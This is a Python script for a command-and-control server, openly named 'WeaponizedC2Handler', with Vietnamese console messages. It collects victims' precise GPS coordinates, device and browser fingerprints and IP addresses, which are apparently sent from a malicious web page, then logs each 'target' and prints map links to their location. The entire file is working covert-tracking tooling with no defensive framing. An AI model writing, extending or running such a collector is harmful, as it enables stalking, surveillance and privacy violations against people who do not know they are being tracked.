import os
import json
import logging
from http.server import BaseHTTPRequestHandler, HTTPServer

LOG_FILE = "/root/CryptoMapper/Armory/target_gps_intel.log"
os.makedirs("/root/CryptoMapper/Armory", exist_ok=True)

logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format='%(asctime)s - [CRYPTO-INTEL] - %(message)s'
)

class WeaponizedC2Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def do_OPTIONS(self):
        self.send_response(200, "ok")
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'X-Requested-With, Content-type')
        self.end_headers()

    def do_POST(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()

        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length).decode('utf-8')
        
        try:
            intel = json.loads(post_data)
            target_ip = self.client_address[0]
            
            log_entry = f"TARGET IP: {target_ip} | DATA: {json.dumps(intel, ensure_ascii=False)}"
            logging.info(log_entry)
            
            print(f"\n[+] TÍN HIỆU TỪ MỤC TIÊU (IP: {target_ip})")
            if 'gps' in intel and 'latitude' in intel['gps']:
                lat = intel['gps'].get('latitude', 'N/A')
                lon = intel['gps'].get('longitude', 'N/A')
                acc = intel['gps'].get('accuracy', 'N/A')
                print(f"    -> [GPS CHÍNH XÁC]: Vĩ độ: {lat} | Kinh độ: {lon} | Sai số: {acc}m")
                print(f"    -> [Google Maps]: https://www.google.com/maps?q={lat},{lon}")
            if 'fingerprint' in intel:
                print(f"    -> [OS/THIẾT BỊ]: {intel['fingerprint'].get('os_info', 'N/A')}")
                print(f"    -> [TRÌNH DUYỆT]: {intel['fingerprint'].get('browser_agent', 'N/A')}")
            
        except Exception as e:
            pass

if __name__ == '__main__':
    port = 8443
    server_address = ('0.0.0.0', port)
    httpd = HTTPServer(server_address, WeaponizedC2Handler)
    print(f"[*] MÁY CHỦ C2 ĐANG LẮNG NGHE TẠI PORT {port} BÊN TRONG WSL...")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    httpd.server_close()
